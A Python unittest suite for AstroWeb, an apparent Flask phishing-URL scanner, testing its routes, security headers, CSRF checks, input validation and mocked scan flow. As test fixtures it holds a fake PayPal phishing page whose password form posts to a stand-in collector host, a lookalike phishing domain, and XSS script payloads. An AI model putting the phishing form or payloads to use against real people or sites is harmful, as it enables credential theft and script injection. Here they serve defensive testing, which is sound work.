"""
Tests for app.py (the AstroWeb Flask app).

Run from the project folder:
    python -m unittest test_app -v

No test touches the internet or your real astroweb.db.
"""

import os
import re
import shutil
import tempfile
import unittest
from unittest.mock import patch

# Point the database at a throwaway folder BEFORE app.py is imported.
# "import app" runs create_app() at the bottom of app.py, which would
# otherwise create the real database/astroweb.db.
_TEST_DIR = tempfile.mkdtemp(prefix="astroweb-test-")
os.environ["ASTROWEB_DB_PATH"] = os.path.join(_TEST_DIR, "import.db")
os.environ.setdefault("SECRET_KEY", "test-only-secret-key")

import app as astroweb  # noqa: E402  (must come after the settings above)


def tearDownModule():
    shutil.rmtree(_TEST_DIR, ignore_errors=True)


# A fake phishing page, returned by the mocked fetch_html (no network).
FAKE_PHISHING_PAGE = """
<html><head><title>PayPal Login</title></head>
<body>
  <h1>Your account has been suspended</h1>
  <form action="https://collector-api.ru/save" method="post">
    <input type="password" name="password">
  </form>
</body></html>
"""


def fetch_ok(url):
    return {
        "ok": True,
        "html": FAKE_PHISHING_PAGE,
        "final_url": url,
        "status_code": 200,
        "content_type": "text/html",
        "redirects": [],
        "error": None,
    }


def fetch_failed(url):
    return {
        "ok": False,
        "html": "",
        "final_url": url,
        "status_code": None,
        "content_type": None,
        "redirects": [],
        "error": "Connection timed out.",
    }


class AstroWebTestCase(unittest.TestCase):
    """Fresh app, fresh empty database and fresh session for every test."""

    def setUp(self):
        db_path = os.path.join(_TEST_DIR, f"{self._testMethodName}.db")
        env = patch.dict(os.environ, {"ASTROWEB_DB_PATH": db_path})
        env.start()
        self.addCleanup(env.stop)

        self.application = astroweb.create_app()
        self.application.config["TESTING"] = True
        self.client = self.application.test_client()

    def get_csrf_token(self, client=None):
        response = (client or self.client).get("/")
        match = re.search(
            r'name="csrf_token"\s+value="([^"]+)"',
            response.get_data(as_text=True),
        )
        self.assertIsNotNone(match, "CSRF token was not found.")
        return match.group(1)

    def scan(self, url, token=None):
        """POST a scan with a valid CSRF token, unless one is given."""
        return self.client.post(
            "/scan",
            data={"url": url, "csrf_token": token or self.get_csrf_token()},
        )


# Pages and basic routes
class TestPages(AstroWebTestCase):

    def test_homepage_loads(self):
        response = self.client.get("/")
        self.assertEqual(response.status_code, 200)
        self.assertIn("csrf_token", response.get_data(as_text=True))

    def test_health_endpoint(self):
        response = self.client.get("/health")
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json["status"], "ok")
        self.assertIn("time", response.json)

    def test_history_page_loads(self):
        response = self.client.get("/history")
        self.assertEqual(response.status_code, 200)

    def test_history_handles_bad_query_values(self):
        for query in ("page=-5", "page=abc", "page=99999999", "status=bogus", "status=<script>"):
            with self.subTest(query=query):
                response = self.client.get(f"/history?{query}")
                self.assertEqual(response.status_code, 200)
                self.assertNotIn("<script>", response.get_data(as_text=True))

    def test_unknown_page_returns_404(self):
        response = self.client.get("/this-page-does-not-exist")
        self.assertEqual(response.status_code, 404)

    def test_get_on_scan_is_not_allowed(self):
        response = self.client.get("/scan")
        self.assertEqual(response.status_code, 405)


# Security headers
class TestSecurityHeaders(AstroWebTestCase):

    def test_security_headers(self):
        response = self.client.get("/")

        self.assertEqual(response.headers["X-Frame-Options"], "DENY")
        self.assertEqual(response.headers["X-Content-Type-Options"], "nosniff")
        self.assertIn("Referrer-Policy", response.headers)
        self.assertIn("Permissions-Policy", response.headers)

    def test_csp_blocks_inline_scripts(self):
        csp = self.client.get("/").headers["Content-Security-Policy"]

        self.assertIn("script-src 'self'", csp)
        self.assertIn("frame-ancestors 'none'", csp)
        self.assertNotIn("unsafe-inline", csp)
        self.assertNotIn("unsafe-eval", csp)

    def test_error_pages_also_get_headers(self):
        response = self.client.get("/this-page-does-not-exist")
        self.assertEqual(response.headers["X-Frame-Options"], "DENY")
        self.assertIn("Content-Security-Policy", response.headers)


# CSRF protection
class TestCSRF(AstroWebTestCase):

    def test_csrf_token_required(self):
        response = self.client.post("/scan", data={"url": "https://example.com"})
        self.assertEqual(response.status_code, 400)

    def test_wrong_csrf_token_rejected(self):
        self.get_csrf_token()  # start a session with a real token
        response = self.scan("https://example.com", token="not-the-real-token")
        self.assertEqual(response.status_code, 400)

    def test_token_from_another_session_rejected(self):
        # An attacker's own token must not work in the victim's session.
        attacker = self.application.test_client()
        attacker_token = self.get_csrf_token(client=attacker)

        self.get_csrf_token()  # victim's session
        response = self.scan("https://example.com", token=attacker_token)
        self.assertEqual(response.status_code, 400)


# Input validation
class TestInputValidation(AstroWebTestCase):

    def test_empty_url_rejected(self):
        response = self.scan("")
        self.assertEqual(response.status_code, 400)

    def test_spaces_only_url_rejected(self):
        response = self.scan("     ")
        self.assertEqual(response.status_code, 400)

    def test_invalid_url_rejected(self):
        with patch.object(
            astroweb,
            "analyze_url",
            return_value={"status": "invalid", "error": "Invalid URL"},
        ):
            response = self.scan("invalid-url")

        self.assertEqual(response.status_code, 400)

    def test_script_in_url_is_escaped(self):
        # Whatever the verdict, the page must never echo raw HTML back (XSS).
        payload = "<script>alert(1)</script>"
        with patch.object(astroweb, "fetch_html", side_effect=fetch_failed):
            response = self.scan(payload)

        self.assertNotIn(payload, response.get_data(as_text=True))

    def test_hostname_with_html_characters_is_rejected(self):
        # A real hostname can only contain letters, digits, dots and hyphens.
        for url in ("<script>alert(1)</script>", "http://a<b.com", "https://<b>x</b>"):
            with self.subTest(url=url):
                with patch.object(astroweb, "fetch_html", side_effect=fetch_failed) as fetch:
                    response = self.scan(url)

                self.assertEqual(response.status_code, 400)
                fetch.assert_not_called()

    def test_huge_request_is_rejected(self):
        response = self.client.post(
            "/scan",
            data={"url": "https://example.com/" + "a" * (2 * 1024 * 1024)},
        )
        self.assertEqual(response.status_code, 413)


# Full scans, with the network mocked out
class TestScanFlow(AstroWebTestCase):

    def test_phishing_page_is_scanned_saved_and_listed(self):
        with patch.object(astroweb, "fetch_html", side_effect=fetch_ok) as fetch:
            response = self.scan("http://paypa1-secure-login.xyz/verify")

        body = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        fetch.assert_called_once()
        self.assertRegex(body, r'id="result" class="result-(suspicious|dangerous)"')

        history = self.client.get("/history").get_data(as_text=True)
        self.assertIn("paypa1-secure-login.xyz", history)

    def test_page_that_cannot_be_fetched_still_gets_a_verdict(self):
        with patch.object(astroweb, "fetch_html", side_effect=fetch_failed):
            with self.assertLogs(astroweb.log, level="WARNING"):
                response = self.scan("https://example.com")

        self.assertEqual(response.status_code, 200)
        self.assertIn("NOT CHECKED", response.get_data(as_text=True))

    def test_html_analyzer_crash_does_not_break_the_scan(self):
        with patch.object(astroweb, "fetch_html", side_effect=fetch_ok), \
             patch.object(astroweb, "analyze_html", side_effect=RuntimeError("boom")):
            with self.assertLogs(astroweb.log, level="ERROR"):
                response = self.scan("https://example.com")

        self.assertEqual(response.status_code, 200)

    def test_database_failure_does_not_break_the_scan(self):
        with patch.object(astroweb, "fetch_html", side_effect=fetch_ok), \
             patch.object(astroweb, "save_verdict", side_effect=RuntimeError("disk full")):
            with self.assertLogs(astroweb.log, level="ERROR"):
                response = self.scan("https://example.com")

        self.assertEqual(response.status_code, 200)

    def test_unexpected_error_shows_safe_500_page(self):
        secret = "internal-secret-detail-12345"
        with patch.object(astroweb, "fetch_html", side_effect=fetch_ok), \
             patch.object(astroweb, "calculate_risk", side_effect=RuntimeError(secret)):
            with self.assertLogs(astroweb.log, level="ERROR"):
                response = self.scan("https://example.com")

        body = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 500)
        self.assertNotIn(secret, body)
        self.assertNotIn("Traceback", body)


if __name__ == "__main__":
    unittest.main()